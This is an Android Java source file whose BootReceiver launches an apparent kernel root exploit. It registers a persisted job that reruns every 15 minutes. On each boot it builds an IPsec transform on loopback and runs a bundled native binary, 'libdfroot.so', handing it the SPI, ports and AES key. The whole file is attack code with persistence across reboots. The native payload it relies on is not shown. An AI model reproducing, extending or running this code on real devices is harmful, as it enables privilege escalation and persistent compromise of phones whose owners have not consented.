package df.rootmin;

import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.app.job.JobInfo;
import android.app.job.JobScheduler;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Build;
import android.util.Log;

import java.io.BufferedReader;
import java.io.File;
import java.io.InputStreamReader;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;

public class BootReceiver extends BroadcastReceiver {
    private static final String TAG = "dfrootmin";
    private static final AtomicBoolean sRunning = new AtomicBoolean(false);
    private static final int RECOVERY_JOB_ID = 1091;

    static boolean acquire() {
        return sRunning.compareAndSet(false, true);
    }

    static void release() {
        sRunning.set(false);
    }

    static boolean isRecoveryAction(String action) {
        return Intent.ACTION_BOOT_COMPLETED.equals(action)
                || "android.intent.action.QUICKBOOT_POWERON".equals(action)
                || "miui.intent.action.BOOT_COMPLETED".equals(action)
                || "com.miui.intent.action.BOOT_COMPLETED".equals(action)
                || Intent.ACTION_MY_PACKAGE_REPLACED.equals(action);
    }

    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent == null || !isRecoveryAction(intent.getAction())) {
            return;
        }
        scheduleJob(context);
        if (!acquire()) {
            return;
        }
        Log.i(TAG, "boot receiver start action=" + intent.getAction());
        final PendingResult pending = goAsync();
        new Thread(() -> {
            try {
                runExploit(context.getApplicationContext());
            } catch (Throwable t) {
                Log.e(TAG, "boot exploit exception", t);
            } finally {
                pending.finish();
                release();
            }
        }, "dfroot-boot").start();
    }

    static void scheduleJob(Context context) {
        JobScheduler js = (JobScheduler) context.getSystemService(
                Context.JOB_SCHEDULER_SERVICE);
        if (js == null) {
            Log.e(TAG, "JobScheduler unavailable");
            return;
        }
        JobInfo job = new JobInfo.Builder(
                RECOVERY_JOB_ID,
                new ComponentName(context, RecoveryJobService.class))
                .setPersisted(true)
                .setPeriodic(15 * 60 * 1000L, 5 * 60 * 1000L)
                .build();
        int rc = js.schedule(job);
        if (rc != JobScheduler.RESULT_SUCCESS) {
            Log.e(TAG, "recovery job schedule failed rc=" + rc);
        }
    }

    private static void log(String msg) {
        Log.i(TAG, "boot: " + msg);
    }

    private static String hex(byte[] b) {
        StringBuilder sb = new StringBuilder(b.length * 2);
        for (byte x : b) sb.append(String.format("%02x", x));
        return sb.toString();
    }

    static void runExploit(Context context) {
        IpSecManager.UdpEncapsulationSocket encapSock = null;
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecTransform transform = null;
        try {
            log("device: " + Build.MODEL + " android " + Build.VERSION.RELEASE
                    + " kernel " + System.getProperty("os.version"));

            File bin = new File(context.getApplicationInfo().nativeLibraryDir,
                    "libdfroot.so");
            log("native: " + bin + " exists=" + bin.exists());
            if (!bin.exists()) {
                log("native binary missing");
                return;
            }

            IpSecManager ipsec = (IpSecManager) context.getSystemService(
                    Context.IPSEC_SERVICE);
            if (ipsec == null) {
                log("IpSecManager unavailable");
                return;
            }

            encapSock = ipsec.openUdpEncapsulationSocket();
            InetAddress loopback = InetAddress.getByName("127.0.0.1");
            spi = ipsec.allocateSecurityParameterIndex(loopback);

            byte[] aesKey = new byte[32];
            new SecureRandom().nextBytes(aesKey);

            DatagramSocket senderSock = new DatagramSocket();
            int senderPort = senderSock.getLocalPort();
            senderSock.close();

            transform = new IpSecTransform.Builder(context)
                    .setEncryption(new IpSecAlgorithm(
                            IpSecAlgorithm.CRYPT_AES_CBC, aesKey))
                    .setIpv4Encapsulation(encapSock, senderPort)
                    .buildTransportModeTransform(loopback, spi);
            log("ipsec ready encap=" + encapSock.getPort()
                    + " sender=" + senderPort
                    + " spi=" + Integer.toUnsignedString(spi.getSpi()));

            List<String> cmd = new ArrayList<>();
            cmd.add(bin.getAbsolutePath());
            cmd.add("--encap-port"); cmd.add(String.valueOf(encapSock.getPort()));
            cmd.add("--sender-port"); cmd.add(String.valueOf(senderPort));
            cmd.add("--spi"); cmd.add(Integer.toUnsignedString(spi.getSpi()));
            cmd.add("--aes-key"); cmd.add(hex(aesKey));

            Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
            BufferedReader r = new BufferedReader(
                    new InputStreamReader(p.getInputStream()));
            for (String line; (line = r.readLine()) != null; ) {
                log(line);
            }
            boolean finished = p.waitFor(600, TimeUnit.SECONDS);
            if (!finished) {
                p.destroy();
                log("native timeout");
            } else {
                log("native exit=" + p.exitValue());
            }
        } catch (Throwable t) {
            log("exception: " + t);
            Log.e(TAG, "boot exploit exception", t);
        } finally {
            try { if (transform != null) transform.close(); } catch (Throwable ignored) {}
            try { if (spi != null) spi.close(); } catch (Throwable ignored) {}
            try { if (encapSock != null) encapSock.close(); } catch (Throwable ignored) {}
        }
    }
}
